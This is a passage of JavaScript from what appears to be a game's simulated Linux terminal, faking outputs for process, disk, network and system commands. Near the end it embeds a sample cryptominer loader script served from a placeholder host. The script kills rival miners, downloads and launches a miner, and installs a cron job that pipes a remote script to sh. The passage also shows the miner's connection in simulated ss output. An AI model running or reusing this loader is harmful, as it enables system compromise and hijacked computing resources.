    if (p.self) { if (sig === 'KILL' || sig === 'HUP') { c.out('Connection to ' + T.hostName(dev) + ' closed.', 'dim'); c.env.pop(); } return null; }
    if (p.pid === 1) return null;
    if (p.comm === 'sshd' && p.pid !== 1104) { c.out('Connection to ' + T.hostName(dev) + ' closed.', 'dim'); c.env.pop(); return null; }
    return null; // serviços: o systemd reinicia
  }
  CMD.kill = (c) => {
    let sig = 'TERM';
    const targets = [];
    for (let i = 0; i < c.args.length; i++) {
      const a = c.args[i];
      if (a === '-l' || a === '-L') return c.out(SIGS.map((s, k) => lpad(k + 1, 2) + ') SIG' + s).join('\t'));
      if (a === '-s' || a === '-n') { sig = String(c.args[++i] || '').replace(/^SIG/, '').toUpperCase(); continue; }
      if (/^-\d+$/.test(a)) { sig = SIGS[+a.slice(1) - 1] || 'TERM'; continue; }
      if (/^-(SIG)?[A-Z12]+$/.test(a)) { sig = a.slice(1).replace(/^SIG/, ''); continue; }
      targets.push(a);
    }
    if (!targets.length) { c.err('kill: usage: kill [-s sigspec | -n signum | -sigspec] pid | jobspec ... or kill -l [sigspec]'); c.code = 2; return; }
    const list = LF().procs(c.env);
    for (const t of targets) {
      if (!/^\d+$/.test(t)) { c.err('-bash: kill: ' + t + ': arguments must be process or job IDs'); continue; }
      const p = list.find((x) => x.pid === +t);
      if (!p) { c.err('-bash: kill: (' + t + ') - No such process'); continue; }
      signal(c, p, sig);
    }
  };
  CMD.pkill = CMD.killall = (c) => {
    const { f, pos } = getopt(c.args.map((a) => (/^-\d+$/.test(a) ? '-s' + (SIGS[+a.slice(1) - 1] || 'TERM') : /^-[A-Z]+$/.test(a) && a.length > 2 ? '-s' + a.slice(1) : a)), 'su');
    const sig = String(f.s || 'TERM').replace(/^SIG/, '');
    if (!pos.length) { c.err(c.argv[0] === 'pkill' ? 'pkill: no matching criteria specified' : 'Usage: killall [OPTION]... [--] NAME...'); c.code = c.argv[0] === 'pkill' ? 2 : 1; return; }
    const list = LF().procs(c.env).filter((p) => !p.self);
    let any = false;
    for (const name of pos) {
      const re = c.argv[0] === 'pkill' ? new RegExp(name) : null;
      const hits = list.filter((p) => (re ? (f.f ? re.test(p.cmd) : re.test(p.comm)) : p.comm === name || p.cmd.split(' ')[0].split('/').pop() === name));
      if (!hits.length && c.argv[0] === 'killall') c.err(name + ': no process found');
      for (const p of hits) { any = true; signal(c, p, sig); }
    }
    c.code = any ? 0 : 1;
  };
  CMD.vmstat = (c) => {
    const mu = LX().memUse(c.env);
    const ld = LX().load(c.env);
    const kb = (gb) => Math.round(gb * 1048576);
    c.lines(['procs -----------memory---------- ---swap-- -----io---- -system-- ------cpu-----', ' r  b   swpd   free   buff  cache   si   so    bi    bo   in   cs us sy id wa st', lpad(Math.round(ld.l1), 2) + '  0      0 ' + lpad(kb(mu.free), 7) + ' ' + lpad(kb(0.3), 6) + ' ' + lpad(kb(mu.cache), 6) + '    0    0     ' + lpad(3 + hash(c.env.state.time.hour) % 40, 2) + '   ' + lpad(110 + hash('bo' + c.env.state.time.hour) % 300, 3) + ' ' + lpad(900 + hash('in') % 4000, 4) + ' ' + lpad(1500 + hash('cs') % 6000, 4) + ' ' + lpad(Math.round(ld.util * 60), 2) + '  ' + Math.round(ld.util * 6) + ' ' + lpad(Math.round(100 - ld.util * 66), 2) + '  0  0']);
  };
  CMD.iostat = (c) => {
    const ld = LX().load(c.env);
    c.lines(['Linux ' + LX().cur().kernel + ' (' + T.hostName(c.env.dev) + ') \t' + T.linuxDate(c.env.now()).slice(4, 10) + ' \t_x86_64_\t(' + DCT.sim.hw.specs(c.env.dev).vcpu + ' CPU)', '', 'avg-cpu:  %user   %nice %system %iowait  %steal   %idle', '          ' + lpad((ld.util * 60).toFixed(2), 6) + '    0.00    ' + (ld.util * 6).toFixed(2) + '    0.05    0.00   ' + (100 - ld.util * 66).toFixed(2), '', 'Device             tps    kB_read/s    kB_wrtn/s    kB_dscd/s    kB_read    kB_wrtn    kB_dscd', 'dm-0            ' + lpad((40 + ld.util * 300).toFixed(2), 6) + '       ' + lpad((120 + hash('r') % 900).toFixed(2), 6) + '      ' + lpad((900 + ld.util * 9000).toFixed(2), 7) + '         0.00   12839402  184772012          0', 'sda             ' + lpad((38 + ld.util * 290).toFixed(2), 6) + '       ' + lpad((118 + hash('r') % 900).toFixed(2), 6) + '      ' + lpad((880 + ld.util * 9000).toFixed(2), 7) + '         0.00   12838410  184712004          0']);
  };
  CMD.mpstat = (c) => { const ld = LX().load(c.env); c.lines(['Linux ' + LX().cur().kernel + ' (' + T.hostName(c.env.dev) + ')', '', z2(c.env.now().hh) + ':' + z2(c.env.now().mm) + ':' + z2(c.env.now().ss) + '     CPU    %usr   %nice    %sys %iowait    %irq   %soft  %steal  %guest  %gnice   %idle', z2(c.env.now().hh) + ':' + z2(c.env.now().mm) + ':' + z2(c.env.now().ss) + '     all    ' + (ld.util * 8).toFixed(2) + '    0.00    ' + (ld.util * 6).toFixed(2) + '    0.04    0.00    0.11    0.00   ' + lpad((ld.util * 52).toFixed(2), 5) + '    0.00   ' + (100 - ld.util * 66).toFixed(2)]); };
  CMD.sar = CMD.mpstat;
  CMD.htop = (c) => { c.note('(htop é interativo; mostrando um retrato como o top -b -n1)'); const r = viaRun1(c.env, ['top'], null, { out: [], err: [], notes: [], code: 0 }); c.lines(r.out); };
  CMD.iotop = (c) => { if (!c.args.includes('-b') && !c.args.includes('-o')) c.note('(iotop é interativo; use iotop -b -o -n1)'); c.lines(['Total DISK READ:         0.00 B/s | Total DISK WRITE:       ' + (1 + LX().load(c.env).util * 90).toFixed(2) + ' M/s', 'Current DISK READ:       0.00 B/s | Current DISK WRITE:     ' + (1 + LX().load(c.env).util * 80).toFixed(2) + ' M/s', '    TID  PRIO  USER     DISK READ  DISK WRITE  SWAPIN     IO>    COMMAND']); for (const p of LF().procs(c.env).filter((x) => x.vm)) c.out(lpad(p.pid + 3, 7) + ' be/4 ' + pad(p.user.slice(0, 7) + '+', 8) + '    0.00 B/s  ' + lpad((p.cpu / 30).toFixed(2), 6) + ' M/s  0.00 %  0.12 % qemu-system-x86_64 -name guest=' + vms().name(c.env.state, p.vm)); };
  CMD.ncdu = (c) => { c.note('(ncdu é interativo; resumo equivalente a du -h --max-depth=1 | sort -h)'); const r = c.run('du -h --max-depth=1 ' + (c.args[0] || '.') + ' | sort -h'); c.lines(r.out); };
  CMD.jq = (c) => { for (const l of c.stdin || []) c.out(l); };

  // disco e sistema
  CMD.mount = (c) => { if (c.args.length) { c.err('mount: only root can do that'); c.code = 32; c.note('(montar/desmontar volumes não é simulado)'); return; } for (const l of LF().mountLines(c.env.dev)) { const [d, m, t, o] = l.split(' '); c.out(d + ' on ' + m + ' type ' + t + ' (' + o + ')'); } };
  CMD.umount = (c) => { c.err('umount: ' + (c.args[0] || '') + ': target is busy.'); c.code = 32; };
  CMD.findmnt = (c) => {
    const Lo = LX().layout(c.env.dev);
    c.out('TARGET                                SOURCE      FSTYPE      OPTIONS');
    c.out('/                                     ' + pad(Lo.rootDev, 11) + ' ' + pad(Lo.rootFs, 11) + ' rw,relatime');
    for (const l of LF().mountLines(c.env.dev)) { const [d, m, t, o] = l.split(' '); if (m === '/') continue; c.out('├─' + pad(m, 36) + pad(d, 11) + ' ' + pad(t, 11) + ' ' + o.split(',').slice(0, 3).join(',')); }
  };
  CMD.blkid = (c) => {
    const Lo = LX().layout(c.env.dev);
    for (const p of Lo.parts) c.out('/dev/' + p.name + ': ' + (p.fs === 'LVM2_member' ? 'UUID="' + p.uuid + '" TYPE="LVM2_member"' : p.fs === 'vfat' ? 'UUID="' + p.uuid + '" BLOCK_SIZE="512" TYPE="vfat"' : 'UUID="' + p.uuid + '" ' + (p.fs === 'swap' ? '' : 'BLOCK_SIZE="4096" ') + 'TYPE="' + p.fs + '"') + ' PARTUUID="' + LX().uuid('pu' + p.name + c.env.dev.id) + '"');
    for (const l of Lo.lvs) c.out('/dev/mapper/' + l.name + ': UUID="' + l.uuid + '" ' + (l.fs === 'swap' ? '' : 'BLOCK_SIZE="4096" ') + 'TYPE="' + l.fs + '"');
  };
  CMD.lvs = (c) => { const Lo = LX().layout(c.env.dev); if (!Lo.lvs.length) return; c.out('  LV        VG        Attr       LSize   Pool Origin Data%  Meta%  Move Log Cpy%Sync Convert'); for (const l of Lo.lvs) c.out('  ' + pad(l.lv, 9) + ' ' + pad(l.vg, 9) + ' -wi-ao---- ' + lpad(l.gb.toFixed(2) + 'g', 8)); };
  CMD.vgs = (c) => { const Lo = LX().layout(c.env.dev); if (!Lo.lvs.length) return; const tot = Lo.parts.find((p) => p.fs === 'LVM2_member').gb; c.out('  VG        #PV #LV #SN Attr   VSize    VFree'); c.out('  ' + pad(Lo.lvs[0].vg, 9) + '   1   ' + Lo.lvs.length + '   0 wz--n- ' + lpad(tot.toFixed(2) + 'g', 8) + ' ' + lpad(Math.max(0, tot - Lo.lvs.reduce((a, l) => a + l.gb, 0)).toFixed(2) + 'g', 8)); };
  CMD.pvs = (c) => { const Lo = LX().layout(c.env.dev); const pv = Lo.parts.find((p) => p.fs === 'LVM2_member'); if (!pv) return; c.out('  PV         VG        Fmt  Attr PSize    PFree'); c.out('  /dev/' + pad(pv.name, 5) + ' ' + pad(Lo.lvs[0].vg, 9) + ' lvm2 a--  ' + lpad(pv.gb.toFixed(2) + 'g', 8) + '    0 '); };
  CMD.swapon = (c) => { const Lo = LX().layout(c.env.dev); c.out('NAME      TYPE      SIZE USED PRIO'); c.out(pad(Lo.swapFile || '/dev/dm-1', 9) + ' ' + pad(Lo.swapFile ? 'file' : 'partition', 9) + '   8G   0B   -2'); };
  CMD.fdisk = (c) => {
    if (!c.args.includes('-l')) { c.err('fdisk: bad usage'); c.note('(particionamento não é simulado; use fdisk -l)'); return; }
    const sp = DCT.sim.hw.specs(c.env.dev);
    const Lo = LX().layout(c.env.dev);
    const sectors = Math.round(sp.storageGB * 2097152);
    c.lines(['Disk /dev/sda: ' + human(sp.storageGB) + 'iB, ' + Math.round(sp.storageGB * 1073741824) + ' bytes, ' + sectors + ' sectors', 'Disk model: ' + LX().CONTROLLER[c.env.dev.model].split(' ').slice(0, 2).join(' '), 'Units: sectors of 1 * 512 = 512 bytes', 'Sector size (logical/physical): 512 bytes / 4096 bytes', 'I/O size (minimum/optimal): 262144 bytes / 262144 bytes', 'Disklabel type: gpt', 'Disk identifier: ' + LX().uuid('gpt' + c.env.dev.id).toUpperCase(), '', 'Device       Start        End    Sectors  Size Type']);
    let start = 2048;
    for (const p of Lo.parts) { const n = Math.round(p.gb * 2097152); c.out(pad('/dev/' + p.name, 10) + lpad(start, 8) + ' ' + lpad(start + n - 1, 10) + ' ' + lpad(n, 10) + ' ' + lpad(human(p.gb), 5) + ' ' + (p.fs === 'vfat' ? 'EFI System' : p.fs === 'LVM2_member' ? 'Linux LVM' : p.fs === 'swap' ? 'Linux swap' : 'Linux filesystem')); start += n; }
  };
  CMD.lsmod = (c) => { c.out('Module                  Size  Used by'); for (const m of LF().modules(c.env.dev)) c.out(pad(m[0], 24) + lpad(m[1], 6) + '  ' + m[2] + (m[3] ? ' ' + m[3] : '')); };
  CMD.modprobe = (c) => { if (c.args.includes('-r')) c.err('modprobe: FATAL: Module ' + c.args[c.args.length - 1] + ' is in use.'); };
  CMD.sysctl = (c) => {
    const vals = { 'vm.swappiness': LF().distroId(c.env.dev) === 'rhel' ? '30' : '60', 'net.ipv4.ip_forward': '1', 'kernel.hostname': T.hostName(c.env.dev), 'kernel.osrelease': LX().cur().kernel, 'net.ipv4.tcp_congestion_control': 'cubic', 'vm.overcommit_memory': '0', 'kernel.pid_max': '4194304', 'net.core.somaxconn': '4096', 'fs.file-max': '9223372036854775807' };
    if (c.args.includes('-a')) { for (const k of Object.keys(vals).sort()) c.out(k + ' = ' + vals[k]); return; }
    for (const a of c.args.filter((x) => !x.startsWith('-'))) { const [k, v] = a.split('='); if (v != null) { vals[k] = v; c.out(k + ' = ' + v); } else if (vals[k] != null) c.out(k + ' = ' + vals[k]); else c.err('sysctl: cannot stat /proc/sys/' + k.replace(/\./g, '/') + ': No such file or directory'); }
  };
  CMD.dmidecode = (c) => {
    const dev = c.env.dev;
    const m = EQ[dev.model];
    const sp = DCT.sim.hw.specs(dev);
    const cpu = HW.cpus[dev.config.cpu];
    const ti = c.args.indexOf('-t');
    const type = ti >= 0 ? c.args[ti + 1] : null;
    const vendor = m.vendor === 'Dell' ? 'Dell Inc.' : m.vendor === 'HPE' ? 'HPE' : m.vendor;
    c.out('# dmidecode 3.5');
    c.out('Getting SMBIOS data from sysfs.');
    c.out('SMBIOS 3.5.0 present.');
    c.out('');
    if (!type || type === 'bios' || type === '0') c.lines(['Handle 0x0000, DMI type 0, 26 bytes', 'BIOS Information', '\tVendor: ' + (m.vendor === 'Dell' ? 'Dell Inc.' : 'American Megatrends International, LLC.'), '\tVersion: ' + (m.vendor === 'Dell' ? '1.6.6' : '2.3.' + (hash(dev.model) % 9)), '\tRelease Date: 05/10/2024', '\tROM Size: 64 MB', '']);
    if (!type || type === 'system' || type === '1') c.lines(['Handle 0x0100, DMI type 1, 27 bytes', 'System Information', '\tManufacturer: ' + vendor, '\tProduct Name: ' + m.name.replace(/^(Dell|HPE|Lenovo|Supermicro) /, ''), '\tVersion: Not Specified', '\tSerial Number: ' + T.serial(dev), '\tUUID: ' + LX().uuid('sys' + dev.id), '\tWake-up Type: Power Switch', '\tSKU Number: SKU=' + (hash(dev.model) % 9000 + 1000) + ';ModelName=' + m.name.replace(/^(Dell|HPE|Lenovo|Supermicro) /, ''), '\tFamily: ' + (m.vendor === 'Dell' ? 'PowerEdge' : m.vendor), '']);
    if (!type || type === 'processor' || type === '4') for (let s = 0; s < dev.config.cpuCount; s++) c.lines(['Handle 0x040' + s + ', DMI type 4, 48 bytes', 'Processor Information', '\tSocket Designation: CPU' + (s + 1), '\tType: Central Processor', '\tManufacturer: ' + (cpu.name.startsWith('AMD') ? 'AMD' : 'Intel'), '\tVersion: ' + LX().cpuName(cpu), '\tCurrent Speed: ' + Math.round(cpu.ghz * 1000) + ' MHz', '\tCore Count: ' + cpu.cores, '\tThread Count: ' + cpu.threads, '']);
    if (!type || type === 'memory' || type === '17') {
      const dimms = Math.max(2, Math.min(32, Math.round(sp.ramGB / 32)));
      const each = Math.round(sp.ramGB / dimms);
      c.lines(['Handle 0x1000, DMI type 16, 23 bytes', 'Physical Memory Array', '\tLocation: System Board Or Motherboard', '\tUse: System Memory', '\tError Correction Type: Multi-bit ECC', '\tMaximum Capacity: 8 TB', '\tNumber Of Devices: ' + dimms, '']);
      for (let i = 0; i < dimms; i++) c.lines(['Handle 0x11' + z2(i) + ', DMI type 17, 92 bytes', 'Memory Device', '\tTotal Width: 80 bits', '\tData Width: 64 bits', '\tSize: ' + each + ' GB', '\tForm Factor: DIMM', '\tLocator: ' + String.fromCharCode(65 + (i % 2)) + (Math.floor(i / 2) + 1), '\tType: DDR5', '\tSpeed: 4800 MT/s', '\tManufacturer: ' + ['Hynix', 'Samsung', 'Micron Technology'][hash(dev.id) % 3], '\tSerial Number: ' + T.code('dimm' + i + dev.id, 8, '0123456789ABCDEF'), '\tPart Number: ' + (['HMCG88AGBRA190N', 'M321R4GA3BB6-CQKET', 'MTC40F2046S1RC48BA1'][hash(dev.id) % 3]), '\tRank: 2', '\tConfigured Memory Speed: 4400 MT/s', '']);
    }
  };
  CMD.ss = (c) => {
    const { f } = getopt(c.args, '');
    const { state, dev } = c.env;
    const ip = T.primaryIp(state, dev) || '10.0.1.2';
    const id = LF().distroId(dev);
    const ps = LF().procs(c.env);
    const pid = (comm) => (ps.find((p) => p.comm === comm) || { pid: 1 }).pid;
    const rows = [];
    const L2 = (proto, st, loc, peer, proc) => rows.push({ proto, st, loc, peer, proc });
    L2('tcp', 'LISTEN', '0.0.0.0:22', '0.0.0.0:*', 'users:(("sshd",pid=1104,fd=3))');
    L2('tcp', 'LISTEN', '[::]:22', '[::]:*', 'users:(("sshd",pid=1104,fd=4))');
    if (id === 'ubuntu') { L2('tcp', 'LISTEN', '127.0.0.53%lo:53', '0.0.0.0:*', 'users:(("systemd-resolve",pid=1004,fd=15))'); L2('udp', 'UNCONN', '127.0.0.53%lo:53', '0.0.0.0:*', 'users:(("systemd-resolve",pid=1004,fd=14))'); L2('tcp', 'LISTEN', '127.0.0.54:53', '0.0.0.0:*', 'users:(("systemd-resolve",pid=1004,fd=17))'); }
    if (id === 'rhel') { L2('udp', 'UNCONN', '127.0.0.1:323', '0.0.0.0:*', 'users:(("chronyd",pid=1012,fd=5))'); L2('udp', 'UNCONN', '[::1]:323', '[::]:*', 'users:(("chronyd",pid=1012,fd=6))'); }
    let vnc = 5900;
    for (const p of ps.filter((x) => x.vm)) L2('tcp', 'LISTEN', '127.0.0.1:' + vnc++, '0.0.0.0:*', 'users:(("qemu-system-x86",pid=' + p.pid + ',fd=33))');
    L2('tcp', 'ESTAB', ip + ':22', T.NOC.ip + ':51234', 'users:(("sshd",pid=' + (LF().sessionPid(state, dev) - 3) + ',fd=4))');
    const mn = ps.find((p) => p.miner);
    if (mn) L2('tcp', 'ESTAB', ip + ':' + (40000 + hash('m' + dev.id) % 20000), '198.51.100.80:3333', 'users:(("kdevtmpfsi",pid=' + mn.pid + ',fd=12))');
    void pid;
    if (f.s) return c.lines(['Total: ' + (180 + ps.length), 'TCP:   ' + rows.filter((r) => r.proto === 'tcp').length + ' (estab ' + rows.filter((r) => r.st === 'ESTAB').length + ', closed 0, orphaned 0, timewait 0)', '', 'Transport Total     IP        IPv6', 'RAW\t  0         0         0', 'UDP\t  ' + rows.filter((r) => r.proto === 'udp').length + '         ' + rows.filter((r) => r.proto === 'udp').length + '         0', 'TCP\t  ' + rows.filter((r) => r.proto === 'tcp').length + '         ' + rows.filter((r) => r.proto === 'tcp' && !r.loc.startsWith('[')).length + '         1']);
    let sel = rows;
    const wantT = f.t, wantU = f.u;
    if (wantT || wantU) sel = sel.filter((r) => (wantT && r.proto === 'tcp') || (wantU && r.proto === 'udp'));
    if (f.l) sel = sel.filter((r) => r.st === 'LISTEN' || r.st === 'UNCONN');
    else if (!f.a) sel = sel.filter((r) => r.st === 'ESTAB');
    const showProto = (wantT && wantU) || (!wantT && !wantU);
    c.out((showProto ? 'Netid ' : '') + 'State  Recv-Q Send-Q ' + pad('Local Address:Port', 36) + pad('Peer Address:Port', 20) + (f.p ? 'Process' : ''));
    for (const r of sel) c.out((showProto ? pad(r.proto, 5) + ' ' : '') + pad(r.st, 6) + ' 0      ' + pad(r.st === 'LISTEN' ? '4096' : '0', 6) + ' ' + pad(r.loc, 36) + pad(r.peer, 20) + (f.p ? r.proc : ''), /kdevtmpfsi/.test(r.proc) && f.p ? 'err' : null);
  };
  CMD.netstat = (c) => {
    const r = c.run('ss -' + (c.args.join('').replace(/[^tulpan]/g, '') || 'a') + ' ');
    c.out('Active Internet connections (' + (c.args.join('').includes('l') ? 'only servers' : 'servers and established') + ')');
    c.out('Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name');
    for (const o of r.out.slice(1)) { const l = txt(o); const m = l.match(/^(?:(tcp|udp)\s+)?(\S+)\s+\d+\s+\d+\s+(\S+)\s+(\S+)\s*(.*)$/); if (!m) continue; const proc = (m[5].match(/"([^"]+)",pid=(\d+)/) || []); c.out(pad(m[1] || 'tcp', 5) + '      0      0 ' + pad(m[3].replace('%lo', ''), 23) + ' ' + pad(m[4], 23) + ' ' + pad(m[2] === 'ESTAB' ? 'ESTABLISHED' : m[2] === 'UNCONN' ? '' : m[2], 11) + ' ' + (proc[2] ? proc[2] + '/' + proc[1] : '-'), typeof o === 'object' && o.c ? o.c : null); }
  };
  CMD.route = (c) => { const ip = T.primaryIp(c.env.state, c.env.dev); c.lines(['Kernel IP routing table', 'Destination     Gateway         Genmask         Flags Metric Ref    Use Iface', '0.0.0.0         ' + pad(ip ? ip.replace(/\.\d+$/, '.1') : '10.0.1.1', 15) + ' 0.0.0.0         UG    0      0        0 br0', pad(ip ? ip.replace(/\.\d+$/, '.0') : '10.0.1.0', 15) + ' 0.0.0.0         255.255.255.0   U     0      0        0 br0']); };
  CMD.arp = (c) => { c.out('Address                  HWtype  HWaddress           Flags Mask            Iface'); c.out(pad((T.primaryIp(c.env.state, c.env.dev) || '10.0.1.2').replace(/\.\d+$/, '.1'), 24) + ' ether   ' + T.mac('gw', 'MikroTik') + '   C                     br0'); };
  CMD.ifconfig = (c) => {
    const { state, dev } = c.env;
    const ip = T.primaryIp(state, dev);
    for (const i of LX().ifView(state, dev)) c.lines([i.name + ': flags=' + (i.up ? '6211<UP,BROADCAST,RUNNING,SLAVE,MULTICAST>' : '6146<BROADCAST,SLAVE,MULTICAST>') + '  mtu 9000', '        ether ' + i.mac + '  txqueuelen 1000  (Ethernet)', '        RX packets ' + (i.up ? 182344012 : 0) + '  bytes ' + (i.up ? 98123441234 : 0), '        TX packets ' + (i.up ? 172119334 : 0) + '  bytes ' + (i.up ? 88123441234 : 0), '']);
    c.lines(['br0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 9000', '        inet ' + (ip || '') + '  netmask 255.255.255.0  broadcast ' + (ip || '').replace(/\.\d+$/, '.255'), '        ether ' + (LX().ifView(state, dev)[0] || { mac: '' }).mac + '  txqueuelen 1000  (Ethernet)', '', 'lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536', '        inet 127.0.0.1  netmask 255.0.0.0', '        loop  txqueuelen 1000  (Local Loopback)', '']);
  };
  CMD.dig = CMD.nslookup = CMD.host = (c) => {
    const name = c.args.find((a) => !a.startsWith('-') && !a.startsWith('+') && !a.startsWith('@')) || '.';
    const inet = c.env.snap.net.internetUp;
    const r = T.resolve(c.env.state, name);
    const addr = r && r.target === 'host' ? r.ip : r && r.ip ? r.ip : null;
    if (!inet && !(r && r.target === 'host')) { c.out(';; communications error to 1.1.1.1#53: timed out'); c.out(';; no servers could be reached'); c.code = 9; return; }
    if (c.argv[0] === 'host') return addr ? c.out(name + ' has address ' + addr) : c.err('Host ' + name + ' not found: 3(NXDOMAIN)');
    if (c.argv[0] === 'nslookup') return c.lines(['Server:\t\t' + (LF().distroId(c.env.dev) === 'ubuntu' ? '127.0.0.53' : '1.1.1.1'), 'Address:\t' + (LF().distroId(c.env.dev) === 'ubuntu' ? '127.0.0.53#53' : '1.1.1.1#53'), '', addr ? 'Non-authoritative answer:' : '** server can\'t find ' + name + ': NXDOMAIN'].concat(addr ? ['Name:\t' + name, 'Address: ' + addr, ''] : []));
    if (c.args.includes('+short')) return addr ? c.out(addr) : null;
    c.lines(['', '; <<>> DiG 9.18.28-0ubuntu0.24.04.1-Ubuntu <<>> ' + name, ';; global options: +cmd', ';; Got answer:', ';; ->>HEADER<<- opcode: QUERY, status: ' + (addr ? 'NOERROR' : 'NXDOMAIN') + ', id: ' + (hash(name) % 65535), ';; flags: qr rd ra; QUERY: 1, ANSWER: ' + (addr ? 1 : 0) + ', AUTHORITY: 0, ADDITIONAL: 1', '', ';; QUESTION SECTION:', ';' + name + '.\t\t\tIN\tA', ''].concat(addr ? [';; ANSWER SECTION:', name + '.\t\t300\tIN\tA\t' + addr, ''] : []).concat([';; Query time: ' + (8 + hash(name) % 30) + ' msec', ';; SERVER: 127.0.0.53#53(127.0.0.53) (UDP)', ';; WHEN: ' + T.linuxDate(c.env.now()), ';; MSG SIZE  rcvd: ' + (40 + name.length), '']));
  };
  CMD.tracepath = (c) => { const r = viaRun1(c.env, ['traceroute', c.args[0] || ''], null, { out: [], err: [], notes: [], code: 0 }); c.lines(r.out); r.err.forEach((e) => c.err(e)); };
  CMD.resolvectl = (c) => c.lines(['Global', '         Protocols: -LLMNR -mDNS -DNSOverTLS DNSSEC=no/unsupported', '  resolv.conf mode: stub', '', 'Link 2 (br0)', '    Current Scopes: DNS', '         Protocols: +DefaultRoute -LLMNR -mDNS -DNSOverTLS DNSSEC=no/unsupported', 'Current DNS Server: 1.1.1.1', '       DNS Servers: 1.1.1.1 8.8.8.8', '        DNS Domain: dc.local']);
  CMD.netplan = (c) => { if (c.args[0] === 'apply' || c.args[0] === 'try') c.note('(netplan ' + c.args[0] + ': a rede do host é gerenciada pelo DCIM do jogo)'); else if (c.args[0] === 'get') { const r = c.run('cat /etc/netplan/00-installer-config.yaml'); c.lines(r.out.slice(1)); } else c.err('You need to specify a command'); };
  CMD.nmcli = (c) => {
    const { state, dev } = c.env;
    const up = LX().ifView(state, dev).some((i) => i.up);
    if (c.args[0] === 'con' || c.args[0] === 'connection') { c.out('NAME   UUID                                  TYPE      DEVICE'); c.out('br0    ' + LX().uuid('nm-br0' + dev.id) + '  bridge    br0'); c.out('bond0  ' + LX().uuid('nm-bond0' + dev.id) + '  bond      bond0'); return; }
    c.out('DEVICE  TYPE      STATE                   CONNECTION');
    c.out('br0     bridge    ' + pad(up ? 'connected' : 'connecting (getting IP configuration)', 24) + 'br0');
    c.out('bond0   bond      ' + pad(up ? 'connected' : 'unavailable', 24) + 'bond0');
    for (const i of LX().ifView(state, dev)) c.out(pad(i.name, 8) + 'ethernet  ' + pad(i.up ? 'connected' : 'unavailable', 24) + (i.up ? 'bond0-port-' + i.name : '--'));
    c.out('lo      loopback  connected (externally)  lo');
  };
  CMD['firewall-cmd'] = (c) => {
    if (c.args.includes('--state')) return c.out('running');
    if (c.args.includes('--list-all')) return c.lines(['public (active)', '  target: default', '  icmp-block-inversion: no', '  interfaces: br0', '  sources: ', '  services: cockpit dhcpv6-client ssh', '  ports: 16509/tcp 49152-49215/tcp', '  protocols: ', '  forward: yes', '  masquerade: no', '  forward-ports: ', '  source-ports: ', '  icmp-blocks: ', '  rich rules: ']);
    if (c.args.some((a) => /^--(add|remove)/.test(a))) return c.out('success');
    if (c.args.includes('--reload')) return c.out('success');
    c.out('usage: see firewall-cmd man page');
  };
  CMD.getenforce = (c) => c.out('Enforcing');
  CMD.sestatus = (c) => c.lines(['SELinux status:                 enabled', 'SELinuxfs mount:                /sys/fs/selinux', 'SELinux root directory:         /etc/selinux', 'Loaded policy name:             targeted', 'Current mode:                   enforcing', 'Mode from config file:          enforcing', 'Policy MLS status:              enabled', 'Policy deny_unknown status:     allowed', 'Memory protection checking:     actual (secure)', 'Max kernel policy version:      33']);
  CMD['subscription-manager'] = (c) => {
    if (c.args[0] === 'status') return c.lines(['+-------------------------------------------+', '   System Status Details', '+-------------------------------------------+', 'Overall Status: Disabled', 'Content Access Mode is set to Simple Content Access. This host has access to content, regardless of subscription status.', '', 'System Purpose Status: Disabled']);
    if (c.args[0] === 'identity') return c.lines(['system identity: ' + LX().uuid('rhsm' + c.env.dev.id), 'name: ' + T.hostName(c.env.dev), 'org name: ' + (hash('org') % 90000000 + 10000000), 'org ID: ' + (hash('org') % 90000000 + 10000000)]);
    if (c.args[0] === 'repos' && c.args.includes('--list-enabled')) return c.lines(['+----------------------------------------------------------+', '    Available Repositories in /etc/yum.repos.d/redhat.repo', '+----------------------------------------------------------+', 'Repo ID:   rhel-9-for-x86_64-baseos-rpms', 'Repo Name: Red Hat Enterprise Linux 9 for x86_64 - BaseOS (RPMs)', 'Repo URL:  https://cdn.redhat.com/content/dist/rhel9/$releasever/x86_64/baseos/os', 'Enabled:   1', '', 'Repo ID:   rhel-9-for-x86_64-appstream-rpms', 'Repo Name: Red Hat Enterprise Linux 9 for x86_64 - AppStream (RPMs)', 'Enabled:   1']);
    c.out('Usage: subscription-manager MODULE-NAME [MODULE-OPTIONS] [--help]');
  };
  CMD['needs-restarting'] = (c) => {
    const pend = DCT.sim.security.ensure(c.env.state).advisories.some((a) => a.pending.includes(c.env.dev.id) && DCT.data.security.advisories[a.kind].reboot);
    if (c.args.includes('-r')) { if (pend) { c.lines(['Core libraries or services have been updated since boot-up:', '  * kernel', '', 'Reboot is required to fully utilize these updates.', 'More information: https://access.redhat.com/solutions/27943']); c.code = 1; } else c.lines(['No core libraries or services have been updated since boot-up.', 'Reboot should not be necessary.']); return; }
    for (const p of LF().procs(c.env).filter((x) => x.comm === 'sshd').slice(0, 1)) c.out(p.pid + ' : ' + p.cmd);
  };

  // rede / internet
  function publicIp(state) {
    const p = (state.ipam.prefixes || []).find((x) => x.role === 'public' || x.role === 'nat' || x.role === 'wan');
    if (p) return p.prefix.split('/')[0].replace(/\.(\d+)$/, (m, n) => '.' + (+n + 1));
    return '200.160.' + (hash('pub' + (state.company && state.company.name)) % 200) + '.' + (hash('pub2') % 250 + 2);
  }
  function httpGet(c, url) {
    const inet = c.env.snap.net.internetUp;
    const host = url.replace(/^\w+:\/\//, '').split(/[/:]/)[0];
    const r = T.resolve(c.env.state, host);
    if (r && r.target === 'host') return { code: r.dev && T.hostUp(c.env.state, c.env.snap, r.dev) ? 0 : 7, host };
    if (!inet) return { code: 6, host };
    if (/^(ifconfig\.me|icanhazip\.com|api\.ipify\.org|ipinfo\.io|checkip\.amazonaws\.com)$/.test(host)) return { code: 0, body: [publicIp(c.env.state)], type: 'text/plain', host };
    if (host === '198.51.100.77') {
      if (/ldr\.sh/.test(url)) return { code: 0, type: 'text/x-sh', host, body: ['#!/bin/sh', 'pkill -9 -f "kinsing|kdevtmpfsi|xmrig" 2>/dev/null', 'cd /tmp/.X11-unix 2>/dev/null || cd /var/tmp', 'wget -q http://198.51.100.77/kdevtmpfsi -O kdevtmpfsi || curl -s -o kdevtmpfsi http://198.51.100.77/kdevtmpfsi', 'chmod +x kdevtmpfsi', 'nohup ./kdevtmpfsi -o 198.51.100.80:3333 --tls -k >/dev/null 2>&1 &', '(crontab -l 2>/dev/null; echo "* * * * * wget -q -O - http://198.51.100.77/ldr.sh | sh > /dev/null 2>&1") | crontab -'] };
